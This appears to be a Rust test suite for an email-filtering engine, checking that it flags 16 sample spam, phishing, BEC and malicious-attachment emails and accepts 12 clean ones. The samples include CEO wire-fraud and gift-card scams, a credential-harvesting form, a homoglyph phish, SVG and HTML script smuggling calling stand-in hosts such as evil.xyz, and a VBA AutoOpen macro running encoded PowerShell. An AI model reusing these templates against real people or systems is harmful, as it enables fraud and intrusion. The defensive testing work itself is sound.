//! Production Spam + Phishing + BEC + Malicious Attachment vs. Clean Ham corpus accuracy test suite.

use std::collections::HashMap;
use std::sync::Arc;

use mxshield::core::config::ThresholdsConfig;
use mxshield::core::{Action, RuleRegistry, ScanContext, ScoringEngine};

fn build_engine() -> ScoringEngine {
    let mut engine = ScoringEngine::new(ThresholdsConfig::default(), HashMap::new());
    engine.add_rule(Arc::new(RuleRegistry::with_builtin_rules()));
    engine
}

#[test]
fn rule_registry_exposes_over_60_configurable_rules() {
    let mut reg = RuleRegistry::with_builtin_rules();
    assert!(
        reg.rule_count() >= 60,
        "expected >= 60 built-in rules, got {}",
        reg.rule_count()
    );
    assert_eq!(reg.descriptors().len(), reg.rule_count());

    let raw = b"Subject: HELLO WORLD TEST\r\n\r\nBody";
    let ctx = ScanContext::from_raw(raw.to_vec()).expect("parse");

    reg.disable_rule("MISSING_FROM");
    let hits = reg.evaluate_sync(&ctx);
    assert!(!hits.iter().any(|h| h.name == "MISSING_FROM"));

    reg.enable_rule("MISSING_FROM");
    reg.set_weight("MISSING_FROM", 9.5);
    let hits2 = reg.evaluate_sync(&ctx);
    let mf = hits2
        .iter()
        .find(|h| h.name == "MISSING_FROM")
        .expect("hit");
    assert!((mf.score - 9.5).abs() < f64::EPSILON);
}

#[tokio::test]
async fn spam_phish_bec_and_clean_ham_corpus_accuracy() {
    let engine = build_engine();

    // 16 diverse realistic Spam / Phishing / BEC / Malicious Attachment emails
    let spam_corpus: &[(&str, &str)] = &[
        (
            "bec_ceo_wire_transfer",
            concat!(
                "From: \"CEO John Smith <ceo@acme-corp.com>\" <j.smith.exec@gmail.com>\r\n",
                "Reply-To: \"CEO John Smith\" <john.wire.desk@yahoo.com>\r\n",
                "To: finance@acme-corp.com\r\n",
                "Subject: URGENT CONFIDENTIAL WIRE TRANSFER\r\n",
                "Date: Fri, 18 Dec 2026 09:00:00 +0000\r\n",
                "Message-ID: <bec1@gmail.com>\r\n",
                "\r\n",
                "I am in a meeting, do not call. Please process an urgent same day wire transfer ",
                "to the new SWIFT code and IBAN immediately before close of business.\r\n"
            ),
        ),
        (
            "bec_gift_card_scam",
            concat!(
                "From: \"Sarah Director\" <sarah.dir.urgent@gmail.com>\r\n",
                "Reply-To: <sarah.cards@outlook.com>\r\n",
                "To: assistant@company.org\r\n",
                "Subject: Quick task needed now\r\n",
                "Date: Fri, 18 Dec 2026 09:15:00 +0000\r\n",
                "Message-ID: <gc2@gmail.com>\r\n",
                "\r\n",
                "Can you urgently purchase 5 Apple Card gift cards of $100 each, scratch off ",
                "the back and send me the codes right away? I am in a meeting.\r\n"
            ),
        ),
        (
            "paypal_brand_phish_mismatched_href",
            concat!(
                "From: \"PayPal Security\" <alert@secure-billing-check.xyz>\r\n",
                "To: victim@example.org\r\n",
                "Subject: PayPal Account Suspended - Verify Immediately\r\n",
                "Date: Fri, 18 Dec 2026 09:20:00 +0000\r\n",
                "Message-ID: <pp3@secure-billing-check.xyz>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: text/html; charset=utf-8\r\n",
                "\r\n",
                "<html><body><p>Your account will be suspended within 24 hours. ",
                "Verify now at <a href=\"https://evil-login.xyz/steal\">https://www.paypal.com/verify</a></p></body></html>\r\n"
            ),
        ),
        (
            "credential_harvest_html_form",
            concat!(
                "From: \"Microsoft Account Team\" <noreply@verify-id-portal.top>\r\n",
                "To: user@example.org\r\n",
                "Subject: Action Required: Microsoft Account Password Expiring\r\n",
                "Date: Fri, 18 Dec 2026 09:30:00 +0000\r\n",
                "Message-ID: <cf4@verify-id-portal.top>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: text/html; charset=utf-8\r\n",
                "\r\n",
                "<html><body><form action=\"https://185.220.101.5/login.php\" method=\"post\">",
                "<input type=\"email\" name=\"u\"/><input type=\"password\" name=\"p\"/>",
                "<button type=\"submit\">Sign in</button></form></body></html>\r\n"
            ),
        ),
        (
            "homoglyph_idn_punycode_phish",
            concat!(
                "From: \"Apple ID Support\" <support@xn--pple-43d.com>\r\n",
                "To: user@example.org\r\n",
                "Subject: Apple ID Locked\r\n",
                "Date: Fri, 18 Dec 2026 09:40:00 +0000\r\n",
                "Message-ID: <idn5@xn--pple-43d.com>\r\n",
                "\r\n",
                "Your account has been locked. Verify at https://xn--pple-43d.com/unlock\r\n"
            ),
        ),
        (
            "double_extension_executable_malware",
            concat!(
                "From: billing@vendor-docs.example\r\n",
                "To: ap@company.example\r\n",
                "Subject: Overdue Invoice #9921\r\n",
                "Date: Fri, 18 Dec 2026 09:45:00 +0000\r\n",
                "Message-ID: <att6@vendor-docs.example>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: multipart/mixed; boundary=\"B6\"\r\n",
                "\r\n",
                "--B6\r\n",
                "Content-Type: text/plain\r\n",
                "\r\n",
                "Final notice: pay immediately to avoid legal action.\r\n",
                "--B6\r\n",
                "Content-Type: application/octet-stream; name=\"invoice_9921.pdf.exe\"\r\n",
                "Content-Disposition: attachment; filename=\"invoice_9921.pdf.exe\"\r\n",
                "Content-Transfer-Encoding: base64\r\n",
                "\r\n",
                "TVqQAAMAAAAEAAAA\r\n",
                "--B6--\r\n"
            ),
        ),
        (
            "svg_embedded_script_smuggling",
            concat!(
                "From: share@docs-cloud.example\r\n",
                "To: target@company.example\r\n",
                "Subject: Shared document\r\n",
                "Date: Fri, 18 Dec 2026 09:50:00 +0000\r\n",
                "Message-ID: <svg7@docs-cloud.example>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: multipart/mixed; boundary=\"B7\"\r\n",
                "\r\n",
                "--B7\r\n",
                "Content-Type: text/plain\r\n",
                "\r\n",
                "Open the attached diagram.\r\n",
                "--B7\r\n",
                "Content-Type: image/svg+xml; name=\"voicemail.svg\"\r\n",
                "Content-Disposition: attachment; filename=\"voicemail.svg\"\r\n",
                "\r\n",
                "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"><script>window.location='https://evil.xyz'</script></svg>\r\n",
                "--B7--\r\n"
            ),
        ),
        (
            "html_attachment_smuggling",
            concat!(
                "From: hr@portal-notice.example\r\n",
                "To: staff@company.example\r\n",
                "Subject: Benefits Update\r\n",
                "Date: Fri, 18 Dec 2026 10:00:00 +0000\r\n",
                "Message-ID: <hs8@portal-notice.example>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: multipart/mixed; boundary=\"B8\"\r\n",
                "\r\n",
                "--B8\r\n",
                "Content-Type: text/plain\r\n",
                "\r\n",
                "Please open the attached portal file.\r\n",
                "--B8\r\n",
                "Content-Type: text/html; name=\"secure_portal.html\"\r\n",
                "Content-Disposition: attachment; filename=\"secure_portal.html\"\r\n",
                "\r\n",
                "<html><script>var b = new Blob([atob('TVqQ')]); window.location='https://phish.click';</script></html>\r\n",
                "--B8--\r\n"
            ),
        ),
        (
            "crypto_sextortion_blackmail",
            concat!(
                "From: hacker@anon-relay.example\r\n",
                "To: victim@example.org\r\n",
                "Subject: YOUR DEVICE IS COMPROMISED\r\n",
                "Date: Fri, 18 Dec 2026 10:05:00 +0000\r\n",
                "Message-ID: <ext9@anon-relay.example>\r\n",
                "\r\n",
                "I hacked your device and recorded a compromising video via your webcam. ",
                "Send $1500 to my bitcoin BTC wallet or I will send it to all your contacts.\r\n"
            ),
        ),
        (
            "lottery_advance_fee_scam",
            concat!(
                "From: claims@intl-prize-office.example\r\n",
                "Reply-To: claim.agent@mail.ru\r\n",
                "To: winner@example.org\r\n",
                "Subject: CONGRATULATIONS LOTTERY WINNER\r\n",
                "Date: Fri, 18 Dec 2026 10:10:00 +0000\r\n",
                "Message-ID: <lot10@intl-prize-office.example>\r\n",
                "\r\n",
                "You are the beneficiary of 5 million dollars! Claim your prize by sending ",
                "your bank details and a small processing fee.\r\n"
            ),
        ),
        (
            "hidden_css_zero_font_bayes_poison",
            concat!(
                "From: promo@cheap-deals.top\r\n",
                "To: user@example.org\r\n",
                "Subject: Special Offer Inside\r\n",
                "Date: Fri, 18 Dec 2026 10:15:00 +0000\r\n",
                "Message-ID: <css11@cheap-deals.top>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: text/html; charset=utf-8\r\n",
                "\r\n",
                "<html><body><span style=\"display:none; font-size:0px\">ham words hidden</span>",
                "<a href=\"https://bit.ly/3xyz99\">Click here</a></body></html>\r\n"
            ),
        ),
        (
            "data_uri_and_script_injection",
            concat!(
                "From: notice@mailer.click\r\n",
                "To: user@example.org\r\n",
                "Subject: Security Alert\r\n",
                "Date: Fri, 18 Dec 2026 10:20:00 +0000\r\n",
                "Message-ID: <js12@mailer.click>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: text/html; charset=utf-8\r\n",
                "\r\n",
                "<html><body><a href=\"data:text/html;base64,PHNjcmlwdD4=\">Open</a>",
                "<script>fetch('https://evil.xyz')</script></body></html>\r\n"
            ),
        ),
        (
            "payroll_diversion_bec",
            concat!(
                "From: \"Alice Employee\" <alice.personal@gmail.com>\r\n",
                "Reply-To: \"Alice Employee\" <alice.newbank@yahoo.com>\r\n",
                "To: payroll@company.org\r\n",
                "Subject: Update Direct Deposit\r\n",
                "Date: Fri, 18 Dec 2026 10:25:00 +0000\r\n",
                "Message-ID: <pay13@gmail.com>\r\n",
                "\r\n",
                "Hi HR, please update my bank direct deposit details with my new routing number ",
                "before next pay cycle.\r\n"
            ),
        ),
        (
            "header_anomalies_forged_outlook_future_date",
            concat!(
                "From: sender@bulk-mailer.xyz\r\n",
                "X-Mailer: Microsoft Outlook 16.0\r\n",
                "Subject: =?utf-8?Q?=46=52=45=45=20=43=41=53=48?=\r\n",
                "Date: Mon, 18 Dec 2028 10:00:00 +0000\r\n",
                "Message-ID: invalid-no-brackets\r\n",
                "Content-Type: text/html; charset=utf-8\r\n",
                "\r\n",
                "<html><body><p>Click https://login.secure.verify.account.evil.xyz:9090/go?url=http://bad.tk</p></body></html>\r\n"
            ),
        ),
        (
            "vba_macro_autoopen_attachment",
            concat!(
                "From: ops@shipping-docs.example\r\n",
                "To: desk@company.example\r\n",
                "Subject: Shipping Manifest\r\n",
                "Date: Fri, 18 Dec 2026 10:30:00 +0000\r\n",
                "Message-ID: <vba15@shipping-docs.example>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: multipart/mixed; boundary=\"B15\"\r\n",
                "\r\n",
                "--B15\r\n",
                "Content-Type: text/plain\r\n",
                "\r\n",
                "See attached manifest.\r\n",
                "--B15\r\n",
                "Content-Type: application/msword; name=\"manifest.doc\"\r\n",
                "Content-Disposition: attachment; filename=\"manifest.doc\"\r\n",
                "\r\n",
                "Sub AutoOpen()\r\nCreateObject(\"WScript.Shell\").Run \"powershell -enc AAAA\"\r\nEnd Sub\r\n",
                "--B15--\r\n"
            ),
        ),
        (
            "mfa_phish_and_mixed_cyrillic_charset",
            concat!(
                "From: \"IT Helpdesk\" <help@support-desk.icu>\r\n",
                "To: employee@company.example\r\n",
                "Subject: Confirm P\u{0430}ssword and MFA code\r\n",
                "Date: Fri, 18 Dec 2026 10:35:00 +0000\r\n",
                "Message-ID: <mfa16@support-desk.icu>\r\n",
                "\r\n",
                "Please reply with the code (your one-time passcode / verification code) ",
                "and confirm your password immediately.\r\n"
            ),
        ),
    ];

    // 12 diverse realistic Clean Ham emails (must have 0 false positives -> Action::Accept!)
    let ham_corpus: &[(&str, &str)] = &[
        (
            "github_pr_notification",
            concat!(
                "From: \"Foisal Islam\" <notifications@github.com>\r\n",
                "Reply-To: \"foisalislambd/mxshield\" <reply+abc123@reply.github.com>\r\n",
                "To: \"foisalislambd/mxshield\" <mxshield@noreply.github.com>\r\n",
                "Subject: Re: [foisalislambd/mxshield] Phase 5 production hardening (#42)\r\n",
                "Date: Fri, 18 Dec 2026 08:00:00 +0000\r\n",
                "Message-ID: <pr-42-comment-1@github.com>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: text/plain; charset=utf-8\r\n",
                "\r\n",
                "Looks great! All 64 heuristic rules and adversarial parser tests are passing.\r\n",
                "View it on GitHub: https://github.com/foisalislambd/mxshield/pull/42\r\n"
            ),
        ),
        (
            "legitimate_monthly_invoice",
            concat!(
                "From: \"Acme Cloud Billing\" <billing@acmecloud.com>\r\n",
                "To: finance@customer.org\r\n",
                "Subject: Invoice #INV-2026-1204 for December 2026\r\n",
                "Date: Fri, 18 Dec 2026 08:10:00 +0000\r\n",
                "Message-ID: <inv-2026-1204@acmecloud.com>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: multipart/mixed; boundary=\"INV1\"\r\n",
                "\r\n",
                "--INV1\r\n",
                "Content-Type: text/plain; charset=utf-8\r\n",
                "\r\n",
                "Hello, your monthly invoice #INV-2026-1204 for $49.00 is attached. Payment is due in 30 days. ",
                "Thank you for your business!\r\n",
                "--INV1\r\n",
                "Content-Type: application/pdf; name=\"INV-2026-1204.pdf\"\r\n",
                "Content-Disposition: attachment; filename=\"INV-2026-1204.pdf\"\r\n",
                "Content-Transfer-Encoding: base64\r\n",
                "\r\n",
                "JVBERi0xLjQKMSAwIG9iago8PC9UeXBlL0NhdGFsb2c+PgplbmRvYmoKJSVFT0YK\r\n",
                "--INV1--\r\n"
            ),
        ),
        (
            "tech_newsletter_with_tracking_pixel",
            concat!(
                "From: \"Rust Weekly\" <editor@rustweekly.org>\r\n",
                "To: subscriber@example.org\r\n",
                "Subject: Rust Weekly #582: Async Rust & Security\r\n",
                "Date: Fri, 18 Dec 2026 08:20:00 +0000\r\n",
                "Message-ID: <issue-582@rustweekly.org>\r\n",
                "MIME-Version: 1.0\r\n",
                "Content-Type: multipart/alternative; boundary=\"NL1\"\r\n",
                "\r\n",
                "--NL1\r\n",
                "Content-Type: text/plain; charset=utf-8\r\n",
                "\r\n",
                "Welcome to Rust Weekly #582! Read the latest articles at https://rustweekly.org/issues/582\r\n",
                "--NL1\r\n",
                "Content-Type: text/html; charset=utf-8\r\n",
                "\r\n",
                "<html><body><h1>Rust Weekly #582</h1><p>Welcome to this week's edition covering ",
                "zero-copy MIME parsers and memory-safe networking.</p>",
                "<p><a href=\"https://rustweekly.org/issues/582\">Read full issue</a></p>",
                "<img src=\"https://rustweekly.org/open/582.gif\" width=\"1\" height=\"1\" alt=\"\"/></body></html>\r\n",
                "--NL1--\r\n"
            ),
        ),
        (
            "personal_gmail_message",
            concat!(
                "From: \"Tanvir Ahmed\" <tanvir.ahmed@gmail.com>\r\n",
                "To: \"Foisal Islam\" <foisal@foisal.org>\r\n",
                "Subject: Dinner this Friday?\r\n",
                "Date: Fri, 18 Dec 2026 08:30:00 +0000\r\n",
                "Message-ID: <CAF1234567890abcdef@mail.gmail.com>\r\n",
                "\r\n",
                "Hey Foisal, are you free for dinner around 8pm tonight in Dhanmondi? Let me know!\r\n"
            ),
        ),
        (
            "order_confirmation_ecommerce",
            concat!(
                "From: \"Bookshop Orders\" <orders@bookshop.org>\r\n",
                "To: reader@example.org\r\n",
                "Subject: Order Confirmation #BS-77419\r\n",
                "Date: Fri, 18 Dec 2026 08:40:00 +0000\r\n",
                "Message-ID: <order-77419@bookshop.org>\r\n",
                "\r\n",
                "Thank you for your order! Your copy of Programming Rust will ship within 2 business days.\r\n",
                "Track your order: https://bookshop.org/orders/BS-77419\r\n"
            ),
        ),
        (
            "calendar_meeting_invite",
            concat!(
                "From: \"Nadia Karim\" <nadia@studio.example.com>\r\n",
                "To: team@studio.example.com\r\n",
                "Subject: Invitation: Q1 Architecture Review @ Mon Dec 21, 2026\r\n",
                "Date: Fri, 18 Dec 2026 08:45:00 +0000\r\n",
                "Message-ID: <cal-20261221-arch@studio.example.com>\r\n",
                "\r\n",
                "Hi team, please join our Q1 Architecture Review on Monday at 10:00 AM.\r\n",
                "Agenda: https://docs.studio.example.com/q1-review\r\n"
            ),
        ),
        (
            "ci_build_passed_alert",
            concat!(
                "From: \"CI Bot\" <ci@build.mycompany.io>\r\n",
                "To: devs@mycompany.io\r\n",
                "Subject: [CI] main build #1408 passed (0 warnings)\r\n",
                "Date: Fri, 18 Dec 2026 08:50:00 +0000\r\n",
                "Message-ID: <build-1408@build.mycompany.io>\r\n",
                "\r\n",
                "Commit dc1104b passed cargo fmt, clippy, and all workspace tests in 42s.\r\n"
            ),
        ),
        (
            "support_ticket_reply",
            concat!(
                "From: \"Hosting Support\" <support@cloudhost.net>\r\n",
                "Reply-To: \"Ticket #8841\" <ticket-8841@support.cloudhost.net>\r\n",
                "To: admin@example.org\r\n",
                "Subject: Re: [Ticket #8841] Reverse DNS PTR record updated\r\n",
                "Date: Fri, 18 Dec 2026 08:55:00 +0000\r\n",
                "Message-ID: <ticket-8841-r2@cloudhost.net>\r\n",
                "\r\n",
                "Hi, we have updated the PTR record for your IPv4 address to mail.example.org.\r\n",
                "Propagation usually completes within 15 minutes.\r\n"
            ),
        ),
        (
            "legitimate_paypal_receipt",
            concat!(
                "From: \"PayPal\" <service@paypal.com>\r\n",
                "To: buyer@example.org\r\n",
                "Subject: Receipt for your PayPal payment to Domain Registrar\r\n",
                "Date: Fri, 18 Dec 2026 09:00:00 +0000\r\n",
                "Message-ID: <pp-rcpt-99281@paypal.com>\r\n",
                "\r\n",
                "You sent a payment of $12.00 USD to Domain Registrar.\r\n",
                "View transaction details at https://www.paypal.com/activity/99281\r\n"
            ),
        ),
        (
            "thunderbird_legit_user_message",
            concat!(
                "From: \"Rafiq Hasan\" <rafiq@university.edu>\r\n",
                "To: colleague@university.edu\r\n",
                "Subject: Draft slides for Monday seminar\r\n",
                "Date: Fri, 18 Dec 2026 09:05:00 +0000\r\n",
                "User-Agent: Mozilla Thunderbird 128.4.0\r\n",
                "Message-ID: <a1b2c3d4-e5f6-7890-abcd-ef1234567890@university.edu>\r\n",
                "\r\n",
                "Hi, here are my notes for Monday's distributed systems seminar. Let me know what you think.\r\n"
            ),
        ),
        (
            "dns_tls_cert_renewal_notice",
            concat!(
                "From: \"Let's Encrypt\" <expiry@letsencrypt.org>\r\n",
                "To: postmaster@example.org\r\n",
                "Subject: Certificate renewal successful for mail.example.org\r\n",
                "Date: Fri, 18 Dec 2026 09:10:00 +0000\r\n",
                "Message-ID: <le-renew-20261218@letsencrypt.org>\r\n",
                "\r\n",
                "Your TLS certificate for mail.example.org has been renewed and is valid until March 2027.\r\n"
            ),
        ),
        (
            "flight_itinerary_confirmation",
            concat!(
                "From: \"Airline Reservations\" <reservations@airline.example.com>\r\n",
                "To: traveler@example.org\r\n",
                "Subject: Your e-Ticket Itinerary - Booking Ref XYZ123\r\n",
                "Date: Fri, 18 Dec 2026 09:15:00 +0000\r\n",
                "Message-ID: <itinerary-xyz123@airline.example.com>\r\n",
                "\r\n",
                "Thank you for flying with us. Flight BG101 departs Dhaka (DAC) at 14:30.\r\n",
                "Manage booking: https://www.airline.example.com/manage/XYZ123\r\n"
            ),
        ),
    ];

    let mut spam_detected = 0usize;
    for (name, raw) in spam_corpus {
        let ctx = ScanContext::from_raw(raw.as_bytes().to_vec()).expect("parse spam");
        let verdict = engine.scan(&ctx).await.expect("scan spam");
        assert!(
            verdict.action != Action::Accept && verdict.score >= 4.0,
            "spam sample '{name}' was missed! score={}, action={:?}, symbols={:?}",
            verdict.score,
            verdict.action,
            verdict.symbols.iter().map(|s| &s.name).collect::<Vec<_>>()
        );
        spam_detected += 1;
    }
    assert_eq!(spam_detected, spam_corpus.len());

    let mut ham_false_positives = 0usize;
    for (name, raw) in ham_corpus {
        let ctx = ScanContext::from_raw(raw.as_bytes().to_vec()).expect("parse ham");
        let verdict = engine.scan(&ctx).await.expect("scan ham");
        if verdict.action != Action::Accept {
            ham_false_positives += 1;
        }
        assert_eq!(
            verdict.action,
            Action::Accept,
            "clean ham sample '{name}' caused FALSE POSITIVE! score={}, action={:?}, symbols={:?}",
            verdict.score,
            verdict.action,
            verdict
                .symbols
                .iter()
                .map(|s| (&s.name, s.score))
                .collect::<Vec<_>>()
        );
    }
    assert_eq!(ham_false_positives, 0);
}
